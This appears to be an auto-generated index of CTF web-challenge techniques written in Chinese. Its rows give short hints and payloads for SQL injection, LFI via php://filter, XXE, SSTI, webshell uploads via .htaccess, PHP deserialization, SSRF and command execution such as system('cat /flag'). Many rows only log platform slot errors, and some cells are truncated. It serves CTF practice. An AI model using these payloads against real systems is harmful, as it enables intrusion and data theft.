# 套路速查索引（解题时 grep 这个文件）

> 用法：`grep -i "<关键词>" references/INDEX.md`。命中的突破口是假设线索；完整推理链按题名 `grep -a "题名" references/playbook.md`。
> 关键词列覆盖信号/工具/算法/现象；读库只为立假设，命中不等于答案。本文件由 run.py 在每次 sync/wrap 后自动重建。

格式：题型 | 题名 | 关键词 | 突破口

## WEB (364)
WEB | 过滤变长 → 反序列化字符串逃逸 · Web/PHP | filter() 把关键词替换成更长的词（where5 → hacker6）；序列化串整体过一遍 filter；profile.php 里 where 出现 x 次，逃逸串长 34（";}s:5:"photo";s:10 | where 出现 x 次，逃逸串长 34（";}s:5:"photo";s:10:"config.php";}），解 5x+34 = 6x 得 x=3
WEB | 报错注入 + 函数黑名单逐个换 · Web/SQLi | 明文 MySQL 语法错误；extractvalue/updatexml 有 XPATH 回显；substr/mid 被 WAF 拦但 le left() + right() 各取 30 字节，靠重叠部分拼完整值；表名用 | left() + right() 各取 30 字节，靠重叠部分拼完整值；表名用 group_concat 被截断时，用 right() 直接看尾部关键
WEB | 主动制造错误读全局变量 · Web/PHP | 源码里 set_error_handler(function() use(&$fl4g){ print $fl4g; }) 且注册在某个拼接 $fl4g .= $array 触发 Array to string conv | $fl4g .= $array 触发 Array to string conversion；ctf[]=1 即出 flag。字符串不报错、数组才报错，
WEB | 明文身份 / 前端数据即答案 · Web/信息泄露 | 题面主动给一组合法凭据（cookie/monster）；登录后 Set-Cookie: username=cookie 是明文；或 flag Cookie: username=admin 直接越权；data.js 里形如 | Cookie: username=admin 直接越权；data.js 里形如 "ZmxhZw==":"Vk5DVEYlN0J..." 的键值对是 b
WEB | 布尔盲注：两种文案 = 两条通道 · Web/SQLi | 同一参数返回两种固定文案（Hello, glzjin... / Do you want to be my girlfriend?）；题面直接 if((ascii(substr((select(flag)from(flag | if((ascii(substr((select(flag)from(flag)),N,1))>M),1,2) 二分，每字符 7 次请求；真值对应哪一
WEB | 关键词检测 + 目录穿越同时满足 · Web/LFI | if(strpos($file,"woofers")!==false || strpos($file,"index")) include($ ?category=php://filter/convert.base64-e | ?category=php://filter/convert.base64-encode/resource=index/../flag，.php 后缀
WEB | 上传：.htaccess + 非 <? 标签 · Web/上传 | 后缀黑名单只放 jpg/png/gif，内容过滤 <?；Content-Type 必须是 image/jpeg；落盘路径回显且目录随机 先传 .htaccess（AddType application/x-httpd-p | 先传 .htaccess（AddType application/x-httpd-php .gif）到同目录，再传带 GIF 头的 shell.gif
WEB | 无括号的属性链 SSTI · Web/SSTI | s.replace('(','').replace(')','') + 把 config/self 设为 None；题目直接给源码 {{url_for.__globals__["current_app"].config[ | {{url_for.__globals__["current_app"].config["FLAG"]}}——url_for 是模板全局函数，__gl
WEB | debug 页面 = 源码 · Web/信息泄露 | 非法输入返回 500 且带 Werkzeug Debugger（CONSOLE_MODE、SECRET、完整 traceback） ?number1=a 触发 int() 异常，traceback 里 flag = "f | ?number1=a 触发 int() 异常，traceback 里 flag = "flag{...}" 原样出现；顺带能看到 EVALEX=tru
WEB | pop 链：__call 的参数是数组 · Web/反序列化 | 四个类互相咬合（__destruct → __toString → __call → __clone → __isset → __invok Sec->var 直接放 eeee 对象（不是 [eeee]）；private | Sec->var 直接放 eeee 对象（不是 [eeee]）；private 属性名要写成 \0Sec\0obj、protected 写 \0*\0
WEB | XXE：直接读文件 · Web/XXE | doLogin.php 用 DOMDocument::loadXML 解析 POST body，空 body 时报 Empty string Content-Type: application/xml + <!DOCTY | Content-Type: application/xml + <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file://
WEB | 严格比较 / 松散比较 + 属性可见性 · Web/反序列化 | __destruct 里 if($this->op === "2") $this->op="1"，process() 里 if($this- O:11:"FileHandler":3:{s:2:"op";i:2;s:8: | O:11:"FileHandler":3:{s:2:"op";i:2;s:8:"filename";s:8:"flag.php";s:7:"conte
WEB | 二次注入：存时转义、用时不再转义 · Web/SQLi | 注册后登录成功，页面出现"发布/申请"表单；addads 有敏感词 WAF（or/and/#/--/updatexml 拦，union/se 1' union select 1,2,3# 作为用户名注册，登录后列表查询变 | 1' union select 1,2,3# 作为用户名注册，登录后列表查询变 where user='1\' union select 1,2,3#
WEB | 双条件：数组绕 md5 + 数字前缀串 · Web/弱类型 | md5($id) === md5($gg) && $id !== $gg，紧接着 !is_numeric($passwd) && $pass ?id[]=1&gg[]=2 + POST passwd=1234567a | ?id[]=1&gg[]=2 + POST passwd=1234567a
WEB | 编码器替换 base64 读源码 · Web/LFI | preg_match('/base|rot/i',$file) 拦掉 convert.base64-encode 和 string.rot1 php://filter/convert.iconv.utf-8.utf-16 | php://filter/convert.iconv.utf-8.utf-16/resource=flag.php，响应尾部是 UTF-16LE（带 
WEB | union 构造身份 + 已知 md5 · Web/SQLi | 登录框报 wrong user! / wrong pass! 两种错；1' 有明文语法错误；1' union select 1,2# 报"列 1' union select 1,'admin','202cb962ac59 | 1' union select 1,'admin','202cb962ac59075b964b07152d234b70'# + pw=123——列顺序
WEB | 前端混淆条件触发 · Web | 页面是静态站（openresty、无 Cookie、Last-Modified 很旧），引用多个可读 JS；某 JS 尾部出现 _0xXXX 识别 obfuscator.io 字符串表（base64 → atob → U | 识别 obfuscator.io 字符串表（base64 → atob → UTF-8 → RC4），密钥写在调用点第二个参数；解码器按索引缓存，每个
WEB | 单引号字符串拼接逃逸 · Web/PHP | 首页直接 highlight_file(__FILE__) 给出全部源码且无任何过滤；可控 GET 值被拼进单引号字符串，写入一个 .php payload 必须以 ];// 收尾——], 闭合数组，// 用来吞掉源码硬 | payload 必须以 ];// 收尾——], 闭合数组，// 用来吞掉源码硬编码追加的 ',]; （那个孤立单引号会开启永不闭合的字符串导致语法错误
WEB | 校验串≠包含串的白名单绕过 · Web/LFI | 首页注释点出 source.php，该文件直接 highlight_file(__FILE__) 给全部源码；白名单只 2 个值；check 先把 checkFile 在本地复刻成纯函数，把候选筛成「能过白名单」的少数几 | 先把 checkFile 在本地复刻成纯函数，把候选筛成「能过白名单」的少数几个，再只对这几个发靶机——可证伪实验放本地，联网请求最小化。明文 ?（②
WEB | ping 型命令注入 · Web/RCE | 题名 Exec / 标题 PING，POST target，<pre> 回显 busybox ping 输出（3 packets）；; && 归约到「解释器拼接」原语，与 SQLi/include 同构；ping 输出很 | 归约到「解释器拼接」原语，与 SQLi/include 同构；ping 输出很长，按行滤掉 PING/bytes from/packets/round
WEB | 输入被拼成 select 表达式列表 · *,1 / sql_mode ·  | POST query=2 回 Array([0]=>1)（返回的是表达式求值而非输入回显）；query=0 空；query=1,2 回 [1 *,1 展开列拿 flag；独立复证 1;set sql_mode=PIPES | *,1 展开列拿 flag；独立复证 1;set sql_mode=PIPES_AS_CONCAT;select 1 得到 1CTF2{...}。两条
WEB | 长度限制 × Unicode 数值 · Web/弱类型 | Only one char(?) allowed! 限制输入 1 个字符；Error parsing money! 说明后端有专门的数值解析 万=10000、亿=1e8、兆=1e12、ↈ=100000 均过；Ⅿ=1000 | 万=10000、亿=1e8、兆=1e12、ↈ=100000 均过；Ⅿ=1000、Ⅷ=8 不够 1337，正好卡在门槛上证明是"数值比较"
WEB | 黑名单枚举的是攻击串，不是协议集合 · Web/文件包含 | 源码 strstr($file,"../")||stristr($file,"tp")||stristr($file,"input")||s php://filter/read=convert.base64-encode | php://filter/read=convert.base64-encode/resource=flag.php 读源码；黑名单越"经典"，越说明它
WEB | eval 即接口文档 · Web/RCE | 页面正文直接印着 eval($_POST["Syc"]); Syc=system('ls /;echo ---;cat /flag'); 一次请求完成定位+读取 | Syc=system('ls /;echo ---;cat /flag'); 一次请求完成定位+读取
WEB | 替换式过滤：每个被删词都要双写 · Web/SQLi | or 1=1 报错、oorr 1=1 成功；报错里出现 infmation_schema、Unknown column 'flag' 从报错残留反推过滤器输出（infmation 说明删 or；select * flag | 从报错残留反推过滤器输出（infmation 说明删 or；select * flag 报列不存在说明删 from）→ 再逐个双写
WEB | 多层上传校验：逐层换等价物 · Web/上传 | 三层不同文案——Not image!（内容）、NOT！php!（后缀）、NO! HACKER! your file included '<? 真 1x1 GIF 过第一层；.phtml 过后缀层；PHP 5 的 <scr | 真 1x1 GIF 过第一层；.phtml 过后缀层；PHP 5 的 <script language="php">...</script> 不含 <
WEB | is_numeric + intval + 松散比较 · Web/弱类型 | if(!is_numeric($key)) exit; $key=intval($key); if($key == $str)，$str 是 key=123（123.0/0123 亦可） | key=123（123.0/0123 亦可）
WEB | 前端校验 = 无校验 · Web/上传 | <form onsubmit="return checkFile()"> 但页面无 checkFile 定义；字段 upload_file； phtml/pht/php7 可执行、php5 被拦；补 submit=upl | phtml/pht/php7 可执行、php5 被拦；补 submit=upload 字段后上传成功
WEB | 反序列化：让 __wakeup 不执行 · Web/PHP | unserialize($_GET['select'])；__wakeup 强制改 username='guest'；__destruct O:4:"Name":3:{s:14:"\0Name\0username";s: | O:4:"Name":3:{s:14:"\0Name\0username";s:5:"admin";s:14:"\0Name\0password";i
WEB | 多段 flag：数量词就是拼装说明 · Web/信息收集 | 题面「找出他泄漏的两个敏感信息」；robots.txt 有 PART ONE:；www.zip 里 $PART_TWO= flag{r0bots_1s_s0_us3ful + _4nd_www.zip_1s_s0_d4n | flag{r0bots_1s_s0_us3ful + _4nd_www.zip_1s_s0_d4ng3rous}
WEB | 提示链：算法 + 缺失密钥 + 渲染入口 · Web/SSTI | /flag.txt 说 flag 在 /fllllllllllllag；/welcome.txt 只有 render；/hints.txt /error?msg={{handler.settings}} 泄露 cooki | /error?msg={{handler.settings}} 泄露 cookie_secret → 本地算 md5(secret+md5(filen
WEB | 逻辑题三道门：身份 / 弱比较 / 长度 · Web/逻辑 | 注释给 is_numeric 拦数字 + ==404 放行；题面「Only Cuit's students」；直接 POST 无任何输出 password=404a（非数字但松散等于 404）+ Cookie: user | password=404a（非数字但松散等于 404）+ Cookie: user=1 + money=1e9（3 字符 = 10 亿，绕长度限制）
WEB | 注入三问：先问能不能读文件 · Web/SQL | 确认字符型注入、有回显位 id=0 union select 1,load_file('/flag')；不行再 into ou | id=0 union select 1,load_file('/flag')；不行再 into outfile 写马；最后才爆库表
WEB | union 注入的两个固定动作 · Web/SQL | 有回显，参数可控 order by N 二分定列数（比 union select 1,2,3 试更快）；id=0 un | order by N 二分定列数（比 union select 1,2,3 试更快）；id=0 union select 1,2 定回显位
WEB | 上传题先判「校验在哪一层」 · Web/Upload | 上传被拒，或上传成功但返回路径 前端校验用 curl -F 绕过；后端黑名单试 .phtml/.php5/.htaccess；有包含 | 前端校验用 curl -F 绕过；后端黑名单试 .phtml/.php5/.htaccess；有包含点就做图片马 + ?file= 相对路径
WEB | 爆破的瓶颈是进程启动，不是网络 · Web/Brute | 口令空间 10⁴~10⁶，提示「几位数字」或给了字典 三要素 —— 参数名/编码、成功判据（长度差/关键字/状态码）、连接复用 | 三要素 —— 参数名/编码、成功判据（长度差/关键字/状态码）、连接复用
WEB | LFI 顺序：直读 → 穿越 → 伪协议 → 日志 · Web/LFI | ?file=、?page=、?path= 参数，内容直接回显 ?file=/flag 一次就中时，不要先上 php://filter（多两个请求且更容易被 WAF | ?file=/flag 一次就中时，不要先上 php://filter（多两个请求且更容易被 WAF 拦）
WEB | 粗心的小李 · WEB | 题面Git测试 .git泄露拖objects,flag在git内旧版index.html | .git泄露拖objects,flag在git内旧版index.html
WEB | afr_1 · WEB | 302跳?p=hello php://filter读源码:include $_GET[p].php,再读flag.php注释 | php://filter读源码:include $_GET[p].php,再读flag.php注释
WEB | SQL注入-2 · WEB | 登录框name注入,if+sleep可用,dump库名note WAF拦from关键字无法读表 | WAF拦from关键字无法读表
WEB | afr_2 · WEB | 静态站一张gif nginx alias缺尾斜杠,/img../flag 穿越 | nginx alias缺尾斜杠,/img../flag 穿越
WEB | afr_3 · WEB | LFI+/proc/self/cwd 读server.py拿secret_key,伪造flask session注入SSTI,file类读 | 读server.py拿secret_key,伪造flask session注入SSTI,file类读flag.py
WEB | [极客大挑战2019]Http · WEB | Secret.php提示链 Referer:Sycsecret.buuoj.cn + UA:Syclover | Referer:Sycsecret.buuoj.cn + UA:Syclover
WEB | SSRF Training · WEB | check拦127/10/172/192段 url=http://0.0.0.0/flag.php 绕ip2long | url=http://0.0.0.0/flag.php 绕ip2long
WEB | XSS闯关 · WEB | 5关payload已构造好 l2反斜杠吞转义,l4/5 javascript:url | l2反斜杠吞转义,l4/5 javascript:url
WEB | [极客大挑战 2019]Http · WEB | HTTP头伪造题:Referer/UA两关已过,第三关本地访问 XFF各种变体+原始socket+Session都不过,openresty网关覆盖X-Forward | XFF各种变体+原始socket+Session都不过,openresty网关覆盖X-Forwarded-For
WEB | [HITCON 2016]Leaking · WEB | WP命中:HITCON2016 Leaking,低版本Node Buffer未清零内存泄露 payload=?data=Buffer(500)循环请求38次内存残留读得hitcon{CTF2{ | payload=?data=Buffer(500)循环请求38次内存残留读得hitcon{CTF2{uuid}}
WEB | [BJDCTF2020]Easy MD5 · WEB | BJDCTF EasyMD5三层:ffifdyop绕md5(,true)注入 GET magic hash QNKCDZO/s878926199a过弱比较 | GET magic hash QNKCDZO/s878926199a过弱比较
WEB | [SWPU2019]Web1 · WEB | WP命中:SWPU2019 Web1注册登录+广告二次注入 空格用//绕过,or被过滤用mysql.innodb_table_stats+无列名注入 | 空格用//绕过,or被过滤用mysql.innodb_table_stats+无列名注入
WEB | [BJDCTF2020]ZJCTF，不过如此 · WEB | ZJCTF php://filter读next.php源码,data://text/plain过text检查 next.php用preg_replace /e,\S*=${getFlag()}触发eval | next.php用preg_replace /e,\S*=${getFlag()}触发eval
WEB | [极客大挑战 2019]Http · WEB | 极客大挑战Http,需Referer=https://Sycsecret.buuoj.cn+UA=Syclover+本地IP 三个头已满足到提示No!!! you can only read this locally | 三个头已满足到提示No!!! you can only read this locally
WEB | [极客大挑战 2019]Http · WEB | 三层header校验链:Referer Sycsecret.buuoj.cn+UA Syclover+XFF127.0.0.1 前两层已过,第三层only-read-locally卡住 | 前两层已过,第三层only-read-locally卡住
WEB | [安洵杯 2019]easy_serialize_php · WEB | 反序列化字符串逃逸:serialize()后filter删flag/php变短 POST覆盖SESSION,6个flag逃逸img值指向d0g3_f1ag.php,提示真flag在 | POST覆盖SESSION,6个flag逃逸img值指向d0g3_f1ag.php,提示真flag在/d0g3_fllllllag
WEB | XSS1 · WEB | n1book XSS闯关5关:alert被劫持触发即跳关,playwright逐关注入 L1-3参数username,L4 jumpUrl/L5 form action卡住,直接访问lev | L1-3参数username,L4 jumpUrl/L5 form action卡住,直接访问level7
WEB | [网鼎杯 2018]Fakebook · WEB | Fakebook SQL注入+SSRF链较长 view.php no参数有mysqli报错但DB连接异常 | view.php no参数有mysqli报错但DB连接异常
WEB | [极客大挑战 2019]Http · WEB | 提示链Referer=Sycsecret.buuoj.cn+UA=Syclover已过前两步 卡在第三步locally,试遍XFF/X-Real-IP/Client-IP/CF-Connecti | 卡在第三步locally,试遍XFF/X-Real-IP/Client-IP/CF-Connecting-IP全无效
WEB | [网鼎杯 2018]Fakebook · WEB | Fakebook注册登录后view.php?no=数字型注入 union//select 1,2,3,序列化UserInfo(blog=file:///var/w | union//select 1,2,3,序列化UserInfo(blog=file:///var/www/html/flag.php)触发SSRF
WEB | [VNCTF2023]象棋王子 · WEB | 前端象棋游戏,赢时showWin(my=1)执行JSFuck [][()!+]编码,node拦截alert执行得flag | [][()!+]编码,node拦截alert执行得flag
WEB | [HCTF 2018]admin · WEB | Unicode欺骗ᴬdmin→Admin→admin,但反复调试重复注册占用了Admin/ADMIN且丢失密码 验证码可从session直接base64解出不需OCR | 验证码可从session直接base64解出不需OCR
WEB | [watevrCTF-2019]Cookie Store · WEB | Flask session未签名,base64解cookie得{money:50} 改money=999999重编码,POST /buy id=2买Flag Cookie | 改money=999999重编码,POST /buy id=2买Flag Cookie
WEB | [RoarCTF 2019]Easy Java · WEB | RoarCTF Easy Java,/Download?filename=GET有前缀限制改POST任意文件下载 下web.xml找FlagController类,下class用javap反编译 | 下web.xml找FlagController类,下class用javap反编译
WEB | [极客大挑战 2019]Http · WEB | 极客大挑战Http,库命中Referer=Sycsecret.buuoj.cn+UA=Syclover 两步header已过(提示变only read locally) | 两步header已过(提示变only read locally)
WEB | [HCTF 2018]admin · WEB | HCTF2018 admin,经典Unicode碰撞注册admın(U+0131)登成admin 注册页有/code验证码图,tesseract OCR识别率低(4位但常出5位)未稳定注册 | 注册页有/code验证码图,tesseract OCR识别率低(4位但常出5位)未稳定注册
WEB | [GYCTF2020]Blacklist · WEB | GYCTF2020 Blacklist,参数inject,select被过滤 读库命中堆叠注入:show databases得ctftraining,show tables得Fl | 读库命中堆叠注入:show databases得ctftraining,show tables得FlagHere,show columns得flag列
WEB | [强网杯 2019]高明的黑客 · WEB | 强网杯2019高明的黑客,源码www.tar.gz含大量php后门需爆破可用文件+参数 库无解法,需下载全站脚本批量测试,超单题预算 | 库无解法,需下载全站脚本批量测试,超单题预算
WEB | [极客大挑战 2019]FinalSQL · WEB | 极客大挑战FinalSQL,参数id在search.php,盲注通道:真=NO!Not this/假=ERROR！！！ 库命中盲注套路但子查询select(flag)from(flag)返Error!(表名或过滤问题) | 库命中盲注套路但子查询select(flag)from(flag)返Error!(表名或过滤问题)
WEB | [极客大挑战 2019]Http · WEB | HTTP头伪造题需靶机,但平台active_count=1/limit=1槽位满,start报409无法启动 缺环境:靶机槽位被占,DELETE旧环境返回NOT_FOUND | 缺环境:靶机槽位被占,DELETE旧环境返回NOT_FOUND
WEB | [HCTF 2018]admin · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [强网杯 2019]高明的黑客 · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [极客大挑战 2019]FinalSQL · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [BUUCTF 2018]Online Tool · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 2023 公开赛道]ez_sql · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [De1CTF 2019]SSRF Me · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 公开赛赛道]我真的会谢 · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 2023 公开赛道]Unserialize？ · W | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 2023 公开赛道]Begin of PHP · W | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [MRCTF2020]Ezpop · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [SUCTF 2019]CheckIn · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [VNCTF2021]Ez_game · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [GXYCTF2019]禁止套娃 · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [b01lers2020]Welcome to Earth · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [网鼎杯 2020 朱雀组]phpweb · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [Dest0g3 520迎新赛]SimpleRCE · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [BJDCTF2020]Mark loves cat · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [FBCTF2019]RCEService · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [RoarCTF 2019]Easy Calc · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 2023 公开赛道]Begin of Upload  | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 公开赛赛道]multiSQL · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 公开赛赛道]BabySSTI_One · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [Dest0g3 520迎新赛]EasySSTI · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [HFCTF2020]EasyLogin · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [2022DASCTF MAY 出题人挑战赛]Power Cookie ·  | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 公开赛赛道]BabySSTI_Two · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 公开赛赛道]So Baby RCE · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [BJDCTF2020]Cookie is so stable · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 2023 公开赛道]游戏高手 · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [网鼎杯 2020 朱雀组]Nmap · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [PWNHUB 公开赛 2018]傻 fufu 的工作日 · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 公开赛赛道]IncludeOne · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [CSCCTF 2019 Qual]FlaskLight · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [DASCTF 2024最后一战｜寒夜破晓，冬至终章]const_pytho | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [CISCN 2019 初赛]Love Math · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [RCTF 2019]Nextphp · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [HarekazeCTF2019]Avatar Uploader 1 · W | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 2023 公开赛道]Upload again! ·  | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [CISCN2019 华北赛区 Day1 Web2]ikun · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [GWCTF 2019]我有一个数据库 · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [HFCTF2021 Quals]Unsetme · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [网鼎杯 2018]Comment · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [网鼎杯2018]Unfinish · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [强网杯 2019]Upload · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [MRCTF2020]PYWebsite · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [MRCTF2020]套娃 · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [BJDCTF2020]The mystery of ip · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 2023 公开赛道]medium_sql · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [SCTF2019]Flag Shop · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [WUSTCTF2020]朴实无华 · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 2023 公开赛道]POP Gadget · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [SWPUCTF 2018]SimplePHP · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [GYCTF2020]FlaskApp · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 2023 公开赛道]R!C!E! · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 公开赛赛道]BabySSTI_Three · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [34C3CTF 2017]urlstorage · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 公开赛赛道]HTTP · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [Dest0g3 520迎新赛]funny_upload · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [GXYCTF2019]StrongestMind · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [pasecactf_2019]flask_ssti · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 2023 公开赛道]Include 🍐 · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [NewStarCTF 公开赛赛道]NotPHP · WEB | WEB靶机题需start但平台active_count=1/limit=1槽位满无法启动 返回409 environment_limit | 返回409 environment_limit
WEB | [极客大挑战 2019]Http · WEB | Secret.php三层header:Referer+UA已过第三层本地访问 重大发现靶机槽位可用(url字段),库旧409结论过期 | 重大发现靶机槽位可用(url字段),库旧409结论过期
WEB | [NewStarCTF 2023 公开赛道]Begin of PHP · W | highlight_file泄露5层PHP源码 L1 md5弱比较0e+L2数组md5===sha1+L3 strcmp数组+L4 2024a+L5 | L1 md5弱比较0e+L2数组md5===sha1+L3 strcmp数组+L4 2024a+L5 extract注入flag5
WEB | [极客大挑战 2019]FinalSQL · WEB | search.php?id SQL盲注,WAF拦and/or/substr,regexp返Error 库命中select(flag)from(flag)但表名问题 | 库命中select(flag)from(flag)但表名问题
WEB | [b01lers2020]Welcome to Earth · WEB | JS游戏源码隐藏路径链chase/leftt/shoot/door/open/fight flag片段在fight.jsscramble需action key未定 | flag片段在fight.jsscramble需action key未定
WEB | [NewStarCTF 公开赛赛道]So Baby RCE · WEB | cmd参数system命令执行,过滤cat/fl/空格/斜杠/星号等 PATH变量展开绕过斜杠未成功,cwd仅index.php | PATH变量展开绕过斜杠未成功,cwd仅index.php
WEB | [Dest0g3 520迎新赛]SimpleRCE · WEB | eval+超长黑名单str_ireplace echo()/phpinfo()可用,glob读根受open_basedir限 | echo()/phpinfo()可用,glob读根受open_basedir限
WEB | [SUCTF 2019]CheckIn · WEB | Upload Labs文件上传,字段fileUpload SUCTF CheckIn需图片马+.user.ini auto_prepend_file多步 | SUCTF CheckIn需图片马+.user.ini auto_prepend_file多步
WEB | [极客大挑战 2019]Http · WEB | 靶机URL可从environment API的access_url取(run.py start显示None是bug),Referer+UA两 第三关本地访问,XFF/Client-IP/X-Real-IP/::1/整数全 | 第三关本地访问,XFF/Client-IP/X-Real-IP/::1/整数全被openresty网关覆盖
WEB | [HCTF 2018]admin · WEB | HCTF2018 admin经典Unicode碰撞admın(U+0131)登admin,验证码session base64可解 库精确命中解法 | 库精确命中解法
WEB | [HCTF 2018]admin · WEB | 已解过skip重复;Unicode碰撞admın注册登录成功但首页显示Hello admın未规范化成admin,无flag 靶机需先删旧环境释放409槽位,URL在environment的access_url | 靶机需先删旧环境释放409槽位,URL在environment的access_url
WEB | [极客大挑战 2019]Http · WEB | 极客大挑战Http三层header校验,Secret.php需Referer+UA+本地IP 库多次卡第三关only-read-locally | 库多次卡第三关only-read-locally
